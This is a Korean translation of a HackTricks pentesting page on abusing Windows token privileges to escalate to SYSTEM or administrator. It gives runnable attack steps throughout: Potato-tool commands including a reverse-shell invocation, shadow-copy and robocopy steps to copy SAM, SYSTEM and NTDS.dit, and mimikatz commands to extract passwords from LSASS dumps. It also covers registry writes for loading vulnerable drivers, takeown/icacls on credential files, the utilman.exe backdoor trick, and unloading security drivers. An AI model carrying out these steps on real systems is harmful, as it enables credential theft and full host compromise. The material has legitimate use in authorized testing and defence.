# <span class="translation-source-anchor" id="abusing-tokens"></span>토큰 악용

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tokens"></span>토큰

**Windows 액세스 토큰이 무엇인지 모른다면** 계속하기 전에 이 페이지를 읽어 보세요:


{{#ref}}
access-tokens.md
{{#endref}}

**이미 보유한 토큰을 악용해 권한을 상승시킬 수 있습니다.**

### SeImpersonatePrivilege

이 권한이 있으면 프로세스는 토큰에 대한 핸들을 얻을 수 있을 때 해당 토큰을 가장할 수 있습니다(생성할 수는 없음). Windows 서비스(DCOM)가 익스플로잇에 대해 NTLM 인증을 수행하도록 유도하면 권한이 높은 토큰을 획득할 수 있습니다. 그러면 SYSTEM 권한으로 프로세스를 실행할 수 있습니다.<sup>[[2]](#references)</sup> 이 기법은 다음과 같은 도구를 사용해 악용할 수 있습니다. [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM)(WinRM을 비활성화해야 함), [SweetPotato](https://github.com/CCob/SweetPotato), [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

로컬 사용자에게 인증된 엔드포인트에 접근할 수 있고 해당 엔드포인트가 호출자가 지정한 URL로 더 높은 권한의 ID를 사용해 요청을 보내는 경우, 루프백 전용 웹 애플리케이션은 별도의 강제 인증 유도 가능성이 될 수 있습니다. 엔드포인트의 권한 부여 및 URL 제한, 실제 아웃바운드 클라이언트 ID와 인증 동작, 그리고 해당 클라이언트가 낮은 권한의 사용자가 제어하는 리스너에 접근할 수 있는지 검토하세요. `SeImpersonatePrivilege`가 활성화되어 있거나 IIS 리스너 또는 URL 가져오기 매개변수가 있다는 사실만으로는 권한이 높은 토큰이나 권한 상승 경로가 입증되지 않습니다. 이 검토는 수동적으로 진행하세요. 열거하는 동안 강제 인증 요청을 보내지 마세요. Microsoft의 [클라이언트 가장](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) 및 [IIS 애플리케이션 풀 ID](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) 문서를 참조하세요.

최신 운영자 참고 사항:

- **JuicyPotato는 구형 도구입니다**: Windows 10 1809+/Server 2019+에서는 **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato** 또는 계속 접근 가능한 RPC/COM 인터페이스에 따라 **PrintSpoofer**를 사용하세요.
- **`LOCAL SERVICE`** 또는 **`NETWORK SERVICE`** 로 실행 중인 서비스를 침해했고 `whoami /priv`에서 `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`가 없는 **필터링된 토큰**이 표시된다면, 먼저 계정의 **기본 권한 집합**을 복구한 다음(예: **FullPowers** 사용) 이후 Potato 계열 도구를 다시 시도하세요.<sup>[[3]](#references)</sup>
- 일부 최신 포크는 원래 도구보다 운영자가 사용하기 편리합니다. 예를 들어 **SigmaPotato**는 리플렉션/메모리 내 실행과 최신 Windows 호환성을 추가하고, **PrintNotifyPotato**는 PrintNotify COM 서비스를 악용하므로 기존 Spooler 경로가 비활성화된 경우 유용한 경우가 많습니다.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

이는 **SeImpersonatePrivilege**와 매우 유사하며, 권한이 높은 토큰을 얻는 데 **같은 방법**을 사용합니다.\
그런 다음 이 권한을 사용해 새 프로세스 또는 일시 중단된 프로세스에 **기본 토큰을 할당할** 수 있습니다. 권한이 높은 가장 토큰이 있으면 기본 토큰을 파생할 수 있습니다(DuplicateTokenEx).\
이 토큰을 사용하면 'CreateProcessAsUser'로 **새 프로세스**를 만들거나, 프로세스를 일시 중단 상태로 만든 다음 **토큰을 설정**할 수 있습니다(일반적으로 실행 중인 프로세스의 기본 토큰은 수정할 수 없습니다).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

이 토큰을 활성화한 경우 **KERB_S4U_LOGON**을 사용해 자격 증명을 몰라도 다른 사용자의 **가장 토큰**을 얻고, 토큰에 **임의의 그룹** (관리자)을 추가하고, 토큰의 **무결성 수준**을 "**중간**"으로 설정하고 이 토큰을 **현재 스레드**에 할당할 수 있습니다(SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

이 권한이 있으면 시스템은 모든 파일에 대한 **읽기 권한을 부여**합니다(읽기 작업으로 제한됨). 레지스트리에서 **로컬 관리자 계정의 암호 해시를 읽는** 데 사용되며, 이후 해시를 이용해 "**psexec**" 또는 "**wmiexec**" 같은 도구를 사용할 수 있습니다(해시 전달 기법). 하지만 다음 두 가지 경우에는 이 기법이 실패합니다. 로컬 관리자 계정이 비활성화된 경우 또는 원격으로 연결하는 로컬 관리자에게서 관리자 권한을 제거하는 정책이 적용된 경우입니다.<sup>[[2]](#references)</sup>\
실제로 가장 안정적인 기본 제공 워크플로는 대개 **VSS + `robocopy /b`** 입니다. 섀도 복사본을 만들고 노출한 다음, **백업 모드**에서 `SAM`/`SYSTEM` 또는 `NTDS.dit`를 복사하면 파일 ACL을 우회할 수 있습니다.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

다음과 같이 **이 권한을 악용**할 수 있습니다:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)에서 **IppSec**을 따라 하기
- 또는 다음의 **Backup Operators를 이용한 권한 상승** 섹션에서 설명한 방법:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

이 권한을 사용하면 파일의 액세스 제어 목록(ACL)과 관계없이 모든 시스템 파일에 대한 **쓰기 권한**을 얻을 수 있습니다. 이를 통해 **서비스 수정**, DLL 하이재킹, Image File Execution Options를 통한 **디버거** 설정 등 다양한 기법으로 권한을 상승시킬 수 있습니다.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege는 강력한 권한입니다. 사용자가 토큰을 가장할 수 있는 경우 특히 유용하지만, SeImpersonatePrivilege가 없는 경우에도 유용합니다. 이 기능을 사용하려면 현재 프로세스와 동일한 사용자를 나타내고 무결성 수준이 현재 프로세스보다 높지 않은 토큰을 가장할 수 있어야 합니다.<sup>[[2]](#references)</sup>

**주요 사항:**

- **SeImpersonatePrivilege 없이 가장하기:** 특정 조건에서는 SeCreateTokenPrivilege를 사용해 토큰을 가장하여 권한을 상승할 수 있습니다.
- **토큰 가장 조건:** 가장에 성공하려면 대상 토큰이 동일한 사용자에게 속하고, 무결성 수준이 가장을 시도하는 프로세스의 무결성 수준보다 낮거나 같아야 합니다.
- **가장 토큰 생성 및 수정:** 사용자는 가장 토큰을 생성한 다음 권한이 있는 그룹의 SID(보안 식별자)를 추가해 토큰을 강화할 수 있습니다.

### SeLoadDriverPrivilege

이 권한이 있으면 특정 `ImagePath` 및 `Type` 값을 사용해 레지스트리 항목을 만들고 프로세스가 **장치 드라이버를 로드 및 언로드**할 수 있습니다. `HKLM`(HKEY_LOCAL_MACHINE)에 직접 쓰기 권한이 제한되어 있으므로, 대신 `HKCU`(HKEY_CURRENT_USER)를 사용할 수 있습니다. 하지만 커널이 `HKCU` 항목을 드라이버 구성으로 인식하도록 하려면 특정 경로가 필요합니다.<sup>[[2]](#references)</sup>

현대적인 공격에서 흔히 사용하는 방식은 **BYOVD** (취약한 드라이버 가져오기)입니다. **서명은 되었지만 취약한** 커널 드라이버를 로드한 다음, 해당 드라이버의 IOCTL을 사용해 보호 기능을 비활성화하거나 커널 코드 실행으로 이어지게 합니다. 최근 Windows 11/Server 빌드에서는 **Microsoft 취약 드라이버 차단 목록** 및/또는 **HVCI/메모리 무결성**으로 인해 오래된 공개 공격 체인이 작동하지 않는 경우가 많으므로, 기존의 `szkg64.sys` 유형 예제가 더 이상 보편적으로 신뢰할 수 없다는 점에 유의하세요.

이 경로는 `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`이며, 여기서 `<RID>`은 현재 사용자의 상대 식별자입니다. `HKCU` 아래에 전체 경로를 만들고 다음 두 값을 설정해야 합니다.<sup>[[2]](#references)</sup>

- `ImagePath`: 실행할 바이너리의 경로
- `Type`: 값은 `SERVICE_KERNEL_DRIVER`(`0x00000001`)입니다.

**단계:**

1. 쓰기 권한이 제한되어 있으므로 `HKLM` 대신 `HKCU`에 액세스합니다.
2. `HKCU` 내에 `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` 경로를 만들고, 여기서 `<RID>`는 현재 사용자의 상대 식별자를 나타냅니다.
3. `ImagePath`를 바이너리의 실행 경로로 설정합니다.
4. `Type`을 `SERVICE_KERNEL_DRIVER`(`0x00000001`)로 설정합니다.

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

이 권한을 악용하는 다른 방법은 [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)에서 확인하세요.

### SeTakeOwnershipPrivilege

이는 **SeRestorePrivilege**와 유사합니다. 이 권한의 주요 기능은 프로세스가 **개체의 소유권을 획득**하도록 허용하는 것으로, WRITE_OWNER 액세스 권한을 부여해 명시적인 임의 액세스 권한이 필요한 상황을 우회합니다. 먼저 대상 레지스트리 키의 소유권을 확보해 쓰기 권한을 얻은 다음, DACL을 변경하여 쓰기 작업을 허용합니다.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

이 권한을 사용하면 다른 프로세스를 **디버깅**할 수 있으며, 메모리 읽기 및 쓰기도 가능합니다. 이 권한을 사용하면 대부분의 바이러스 백신 및 호스트 침입 방지 솔루션을 우회할 수 있는 다양한 메모리 삽입 전략을 활용할 수 있습니다.<sup>[[2]](#references)</sup>

최신 Windows에서는 `SeDebugPrivilege`만으로도 대개 **보호되지 않는 SYSTEM 프로세스**를 열고 해당 토큰을 복제할 수 있지만, **LSASS**에 접근할 수 있다는 보장은 **없습니다**. **RunAsPPL / LSA 보호**가 활성화되어 있으면 `SeDebugPrivilege`가 있어도 보호되지 않는 프로세스는 LSASS를 읽거나 여기에 코드를 삽입할 수 없습니다. 이 경우 `procdump`가 작동할 것이라고 가정하는 대신, 다른 비 PPL SYSTEM 프로세스에서 토큰을 탈취하거나 PPL 우회/BYOVD와 연계하세요. `SeDebugPrivilege`와 `SeImpersonatePrivilege`를 사용하는 전체 토큰 복사 예제는 [이 페이지](sedebug-+-seimpersonate-copy-token.md)를 확인하세요.

#### <span class="translation-source-anchor" id="dump-memory"></span>메모리 덤프

[SysInternals Suite](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)의 [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump)를 사용해 **프로세스 메모리를 캡처**할 수 있습니다. 구체적으로, 이는 **Local Security Authority Subsystem Service(**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** 프로세스에 적용될 수 있습니다. 이 프로세스는 사용자가 시스템에 성공적으로 로그인한 후 사용자 자격 증명을 저장합니다.

그런 다음 이 덤프를 mimikatz에 로드하여 암호를 얻을 수 있습니다:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

이전에 저장된 읽을 수 있는 LSASS 덤프를 현재 계정에 실행 중인 보호 프로세스를 캡처할 권한이 없어도 사용할 수 있을 수 있습니다. 덤프 파일이나 이름이 비슷한 아카이브는 단서로만 취급하세요. 접근 권한과 내용을 확인한 다음, 복구한 자격 증명이 여전히 유효하고 더 높은 권한의 컨텍스트를 제공하는지 평가하세요. 파일 이름만으로는 아카이브에 덤프가 들어 있는지 또는 자격 증명을 재사용할 수 있는지 입증되지 않습니다.

#### <span class="translation-source-anchor" id="rce"></span>원격 코드 실행

`NT SYSTEM` 셸을 얻으려면 다음을 사용할 수 있습니다:

- [**SeDebugPrivilege 악용 (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**SeDebugPrivilege 개념 증명(PoC) (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (PowerShell 스크립트)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

이 권한(볼륨 유지 관리 작업 수행)은 권한이 필요한 볼륨 작업을 지원할 수 있지만, 이것만으로 원시 볼륨 핸들에 대한 읽기 권한이나 임의 파일 접근이 보장되지는 않습니다. 장치 ACL, 토큰 상태, Windows 버전 및 요청된 작업도 여전히 영향을 줍니다. 허용된 볼륨 제어 작업으로 파일 시스템 ACL을 변경할 수도 있습니다. 이는 변경을 수반하며 볼륨 전체에 영향을 미칠 가능성이 있는 작업입니다. CA 호스트에서 인증서를 악용하려면 사용 가능한 개인 키 자료에 대한 접근 권한도 필요하며, EFS로 보호된 파일을 복호화하려면 여전히 권한이 있는 복호화 키 또는 복구 키가 필요합니다. 자세한 사전 요구 사항은 아래를 참조하세요.<sup>[[5]](#references)</sup>

자세한 기법 및 완화 방법을 참조하세요:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>권한 확인

```
whoami /priv
```

**사용 안 함으로 표시된 토큰**은 대개 활성화할 수 있으므로 _사용_ 및 _사용 안 함_ 권한을 모두 악용할 수 있는 경우가 많습니다.

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>모든 토큰 활성화

사용 안 함으로 설정된 권한이 있다면 [**EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) 스크립트를 사용해 모든 토큰을 활성화할 수 있습니다:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

또는 이 [**게시물**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/)에 포함된 **스크립트**를 사용할 수 있습니다.

## <span class="translation-source-anchor" id="table"></span>표

전체 토큰 권한 치트시트는 [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin)에서 확인할 수 있으며, 아래 요약에는 해당 권한을 악용해 관리자 세션을 얻거나 민감한 파일을 읽는 직접적인 방법만 나열합니다.<sup>[[1]](#references)</sup>

| 권한                  | 영향      | 도구                    | 실행 경로                                                                                                                                                                                                                                                                                                                                     | 설명                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**관리자**_ | 타사 도구          | _“potato.exe, rottenpotato.exe, juicypotato.exe 같은 도구를 사용하면 사용자가 토큰을 가장하고 권한을 상승해 NT SYSTEM 권한을 얻을 수 있습니다.”_                                                                                                                                                                                                      | 업데이트해 주신 [Aurélien Chalot](https://twitter.com/Defte_)님께 감사드립니다. 곧 더 레시피처럼 따라 하기 쉬운 형식으로 다시 작성해 보겠습니다.                                                                                                                                                                                         |
| **`SeBackup`**             | **위협**  | _**기본 제공 명령**_ | `robocopy /b` 또는 SeBackup을 지원하는 전용 복사 도우미를 사용해 민감한 파일을 읽습니다.                                                                                                                                                                                                                                                                 | <p>- `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit`, 때로는 `%WINDIR%\MEMORY.DMP`를 가져오는 데 유용합니다.<br><br>- `robocopy`는 편리하지만, 잠겨 있거나 열려 있는 파일을 다룰 때는 SeBackup 전용 cmdlet/API가 더 유연한 경우가 많습니다.</p>                                                                                                   |
| **`SeCreateToken`**        | _**관리자**_ | 타사 도구          | `NtCreateToken`을 사용해 로컬 관리자 권한을 포함한 임의의 토큰을 생성합니다.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**관리자**_ | **PowerShell**          | **비 PPL** SYSTEM 토큰을 복제하거나 보호되지 않은 프로세스의 메모리를 덤프합니다.                                                                                                                                                                                                                                                                 | <p>RunAsPPL/LSA 보호가 활성화되어 있으면 LSASS 덤프가 차단되는 경우가 많습니다.</p><p>스크립트는 [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)에서 확인할 수 있습니다.</p>                                                                                                               |
| **`SeImpersonate`**        | _**관리자**_ | 타사 도구          | **Potato 계열** / 명명된 파이프 가장을 사용해 SYSTEM 권한 프로세스를 실행합니다(`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato` 등).                                                                                                                                                                                    | <p>IIS APPPOOL, MSSQL, 예약된 작업 또는 이미 `SeImpersonatePrivilege`를 보유한 컨텍스트와 같은 서비스 계정에서 가장 실용적입니다.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**관리자**_ | 타사 도구          | <p>1. 서명되었지만 취약한 커널 드라이버를 로드합니다(BYOVD).<br>2. 드라이버의 IOCTL을 사용해 커널 R/W를 얻거나, 보안 도구를 비활성화하거나, SYSTEM으로 권한을 상승시킵니다.<br><br>또는 이 권한을 사용해 <code>fltMC</code> 기본 제공 명령으로 보안 관련 드라이버를 언로드할 수 있습니다. 예: <code>fltMC sysmondrv</code></p>                     | <p> <code>szkg64.sys</code>와 같은 오래된 공개 드라이버는 취약 드라이버 차단 목록/HVCI로 인해 최신 Windows에서 점점 더 많이 차단되고 있습니다.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**관리자**_ | **PowerShell**          | <p>1. SeRestore 권한이 있는 상태에서 PowerShell/ISE를 실행합니다.<br>2. <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>)로 권한을 활성화합니다.<br>3. utilman.exe의 이름을 utilman.old로 변경합니다<br>4. cmd.exe의 이름을 utilman.exe로 변경합니다<br>5. 콘솔을 잠근 뒤 Win+U를 누릅니다</p> | <p>일부 AV 소프트웨어에서 공격을 탐지할 수 있습니다.</p><p>대체 방법은 같은 권한을 사용해 "Program Files"에 저장된 서비스 바이너리를 교체하는 것입니다.</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**관리자**_ | _**기본 제공 명령**_ | <p>1. <code>takeown.exe /f "%windir%\system32"</code><br>2. <code>icacls.exe "%windir%\system32" /grant "%username%":F</code><br>3. cmd.exe의 이름을 utilman.exe로 변경합니다<br>4. 콘솔을 잠근 뒤 Win+U를 누릅니다</p>                                                                                                                                       | <p>일부 AV 소프트웨어에서 공격을 탐지할 수 있습니다.</p><p>대체 방법은 같은 권한을 사용해 "Program Files"에 저장된 서비스 바이너리를 교체하는 것입니다.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**관리자**_ | 타사 도구          | <p>로컬 관리자 권한이 포함되도록 토큰을 조작합니다. SeImpersonate가 필요할 수 있습니다.</p><p>검증 필요.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [gtworek/Priv2Admin - Windows 권한에서 관리자 권한으로 이어지는 악용 경로](https://github.com/gtworek/Priv2Admin)
- [2] [LPE를 위한 토큰 권한 악용](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – 내 권한을 돌려줘! 제발?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (`/b` 백업 모드는 파일/폴더 ACL 검사를 우회함)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – 볼륨 유지 관리 작업 수행(SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → CA 키 유출 → 골든 인증서)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
